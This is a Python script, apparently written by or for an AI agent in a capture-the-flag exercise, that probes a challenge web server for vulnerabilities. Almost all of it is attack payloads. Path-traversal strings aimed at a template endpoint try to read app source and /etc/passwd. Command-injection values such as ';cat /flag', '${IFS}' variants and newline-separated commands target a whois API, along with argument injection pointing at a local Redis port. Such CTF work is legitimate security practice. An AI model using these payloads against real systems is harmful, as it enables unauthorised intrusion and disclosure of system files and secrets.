#!/usr/bin/env python3
import re
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = "http://13e9b7b5e25940d4984da5247fa09d900.chal2.teagod.tech:8003"
OUT = Path(__file__).resolve().parent / "deep_probe"
OUT.mkdir(exist_ok=True)

def request(path, method="GET", data=None, raw_query=None):
    url = urllib.parse.urljoin(BASE + "/", path)
    if raw_query is not None:
        url += "?" + raw_query
    body = None
    headers = {"User-Agent": "codex-ctf-deep-probe"}
    if data is not None:
        body = urllib.parse.urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()
    except Exception as e:
        return "EXC", {"error": repr(e)}, b""

items = []
tpls = [
    "", "about", "style", "index", "index.html", "about.html", "style.css",
    "flag", "flag.txt", "config", "config.py", "app", "app.py", "main", "main.py",
    "templates/about", "templates/style",
    "../app", "../app.py", "../main.py", "../flag", "../flag.txt",
    "../../app.py", "../../../app/app.py", "../../../../etc/passwd",
    "%2e%2e%2fapp.py", "..%2fapp.py", "..%252fapp.py",
]
for tpl in tpls:
    if "%" in tpl:
        st, hd, body = request("/render", raw_query="tpl=" + tpl)
    else:
        st, hd, body = request("/render", raw_query=urllib.parse.urlencode({"tpl": tpl}))
    safe = re.sub(r"[^A-Za-z0-9_.-]+", "_", "render_" + tpl)[:90] or "render_empty"
    (OUT / f"{safe}.body").write_bytes(body)
    items.append((f"render {tpl!r}", st, len(body), body[:500].decode(errors="replace")))

domains = [
    "example.com;id", "example.com%3Bid", "example.com&id", "example.com%26id",
    "example.com&&id", "example.com%26%26id", "example.com|id", "example.com%7Cid",
    "example.com;cat /flag", "example.com;cat${IFS}/flag",
    "example.com;ls /", "example.com;env",
    "example.com\nid", "example.com%0Aid", "example.com\r\nid",
    "a.com -h 127.0.0.1", "a.com --help",
    "-h 127.0.0.1 -p 6379 x", "--help",
    "teagod.tech", "chal2.teagod.tech",
]
for d in domains:
    st, hd, body = request("/api/whois", method="POST", data={"domain": d})
    safe = re.sub(r"[^A-Za-z0-9_.-]+", "_", "domain_" + d)[:90]
    (OUT / f"{safe}.body").write_bytes(body)
    items.append((f"domain {d!r}", st, len(body), body[:800].decode(errors="replace")))

with (OUT / "summary.txt").open("w", encoding="utf-8") as f:
    for name, st, n, preview in items:
        f.write(f"### {name}\nstatus={st} bytes={n}\n{preview}\n\n")
print((OUT / "summary.txt").read_text())
